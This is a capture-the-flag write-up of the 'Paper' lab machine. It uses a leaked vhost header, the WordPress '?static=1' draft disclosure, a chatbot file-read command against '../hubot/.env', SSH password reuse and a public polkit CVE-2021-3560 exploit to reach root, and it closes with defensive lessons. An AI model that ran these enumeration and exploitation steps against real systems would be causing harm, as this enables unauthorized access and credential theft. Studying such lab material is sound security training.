# Paper

![Paper](images/machine.jpg)

## Summary

| | |
|---|---|
| **OS** | Linux (CentOS) |
| **Difficulty** | Easy |
| **IP** | 10.129.136.31 |
| **Date** | 2026-12-05 |

A *The Office*–themed box (Dunder Mifflin / "Blunder Tiffin Inc."). The default Apache page on port `80` leaks a virtual host, `office.paper`, through the `X-Backend-Server` response header. That vhost serves **WordPress 5.2.3**, which is vulnerable to **CVE-2019-17671** — an unauthenticated flaw that renders private and draft posts when `?static=1` is appended to the URL. A hidden draft reveals the secret registration link for an internal **Rocket.Chat** instance. After registering, the `recyclops` chatbot exposes `list`/`file` commands that read arbitrary files; dumping the bot's `.env` leaks the password `Queenofblad3s!23`. The same password logs in over SSH as `dwight` (password reuse). Finally, the host runs a **polkit** version vulnerable to **CVE-2021-3560**, which a public PoC abuses to create a privileged user and escalate to root.

> **Attack path:** `X-Backend-Server` header → `office.paper` vhost → WordPress 5.2.3 draft disclosure (CVE-2019-17671, `?static=1`) → secret Rocket.Chat registration link → `recyclops` bot arbitrary file read → leak `.env` password → SSH password reuse as `dwight` → polkit privilege escalation (CVE-2021-3560) → root

## Enumeration

Full TCP SYN scan across all ports:

```bash
nmap -sS --open -Pn -p- -T5 10.129.136.31
```

![nmap full port scan](images/nmap1.jpg)

Service and version detection on the open ports:

```bash
nmap -sVC --open -Pn -p 22,80,443 10.129.136.31
```

![nmap service scan](images/nmap2.jpg)

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 8.0 |
| 80 | HTTP | Apache httpd 2.4.37 (CentOS) |
| 443 | HTTPS | Apache httpd 2.4.37 (CentOS) |

### Finding the virtual host

Both `80` and `443` serve the default **"HTTP Server Test Page powered by CentOS"**, and directory brute-forcing against the IP finds nothing useful:

```bash
gobuster dir -u http://10.129.136.31/ -w /usr/share/wordlists/dirb/big.txt
```

![gobuster on the IP](images/gobuster.jpg)

Inspecting the raw HTTP response headers reveals a backend virtual host that is not served by default:

```bash
curl -I http://10.129.136.31/
```

```
X-Backend-Server: office.paper
```

![X-Backend-Server header](images/domain.jpg)

Add the vhost to `/etc/hosts`:

```bash
echo "10.129.136.31 office.paper" | sudo tee -a /etc/hosts
```

Browsing to `http://office.paper` now serves a WordPress blog, **"Blunder Tiffin Inc."** — the Dunder Mifflin parody:

![office.paper WordPress site](images/web1.jpg)

Directory enumeration against the vhost confirms WordPress, and Wappalyzer reports version **5.2.3**:

```bash
gobuster dir -u http://office.paper -w /usr/share/wordlists/dirb/big.txt
```

![gobuster on office.paper](images/gobuster1.jpg)

A `wpscan` run confirms the version and flags the relevant vulnerability:

```bash
wpscan --url http://office.paper --api-token <token> --enumerate vp --plugins-detection passive
```

![wpscan run](images/wpscan.jpg)

![wpscan CVE-2019-17671](images/wpscan2.jpg)

## Exploitation / Foothold

### Draft disclosure — CVE-2019-17671

WordPress `<= 5.2.3` allows unauthenticated users to view private and draft posts by appending `?static=1` to the site URL ([exploit-db 47690](https://www.exploit-db.com/exploits/47690)). Requesting:

```
http://office.paper/?static=1
```

reveals hidden draft content, including a secret reminder and the **registration URL for a new internal chat system**:

```
# Secret Registration URL of new Employee chat system
http://chat.office.paper/register/8qozr226AhkCHZdyY
```

![Draft content leaked via ?static=1](images/web2.jpg)

Add `chat.office.paper` to `/etc/hosts` and open the registration link — it is a **Rocket.Chat** instance. Register a new account:

![Rocket.Chat registration](images/register.jpg)

Once logged in, the `#general` channel mentions a bot named **`recyclops`** that accepts direct messages:

![Rocket.Chat general channel](images/chat.jpg)

### Abusing the recyclops bot

Messaging `recyclops` shows it supports helper commands — notably `list` (equivalent to `ls`) and `file` (equivalent to `cat`) — which can be pointed at arbitrary paths. The bot (a Hubot instance) stores its configuration in a `.env` file one directory up, so reading it leaks credentials:

```
file ../hubot/.env
```

The dumped `.env` contains the bot's Rocket.Chat password:

```
export ROCKETCHAT_USER=recyclops
export ROCKETCHAT_PASSWORD=Queenofblad3s!23
```

![recyclops leaks the .env password](images/chat_password.jpg)

### SSH via password reuse

The credential `recyclops:Queenofblad3s!23` does not work for SSH, but the password is **reused by the system user `dwight`**. Log in over SSH:

```bash
ssh dwight@10.129.136.31
# password: Queenofblad3s!23
```

The user flag is readable as `dwight`:

```bash
cat user.txt
```

![SSH as dwight — user flag](images/ssh-as-dwight.jpg)

## Privilege Escalation

### CVE-2021-3560 — polkit

Enumeration shows `dwight` cannot use `sudo`, but the host is CentOS 8 running a vulnerable **polkit** (`polkit-0.115-6.el8`) with the Accounts service and polkit agent present — the prerequisites for **CVE-2021-3560**, a local privilege escalation that lets an unprivileged user create a new user with administrator rights by racing the polkit authentication check.

```bash
id ; sudo -l
rpm -qa polkit
find / -perm -4000 -type f 2>/dev/null
```

![Privilege escalation enumeration](images/privesc1.jpg)

Using the public PoC ([secnigma/CVE-2021-3560-Polkit-Privilege-Esclation](https://github.com/secnigma/CVE-2021-3560-Polkit-Privilege-Esclation)), run the exploit. Because the attack is a race condition it may need to be run several times before it succeeds:

```bash
./priv_esc.sh
```

Once the injected user is created, switch to it and drop into a root shell:

```bash
su testing
# then:
sudo bash
```

The resulting shell is `root`, and the root flag is readable:

```bash
cat /root/root.txt
```

![Root shell via CVE-2021-3560 — root flag](images/privesc2-root-evidence.jpg)

## Flags

| Flag | Location |
|------|----------|
| User | `/home/dwight/user.txt` |
| Root | `/root/root.txt` |

> Flag values are not published.

## Conclusion & Lessons Learned

- **Response headers leak architecture:** the whole box opened up because `X-Backend-Server` exposed a virtual host that the default site hid. Always inspect raw headers, not just rendered pages.
- **Patch WordPress and read version banners:** `5.2.3` was end-of-the-road for the `?static=1` draft disclosure (CVE-2019-17671). Drafts are *not* a safe place to store secrets.
- **Treat chatbots as code execution surfaces:** the `recyclops` `file`/`list` helpers were effectively an arbitrary file-read primitive, and the bot's own `.env` gave up a password.
- **Password reuse bridges services:** a chatbot credential became SSH access because `dwight` reused it. Separate secrets per service and per account.
- **Keep polkit patched:** CVE-2021-3560 turned an ordinary local user into root on an unpatched CentOS 8 host. Apply vendor updates for privileged system daemons promptly.
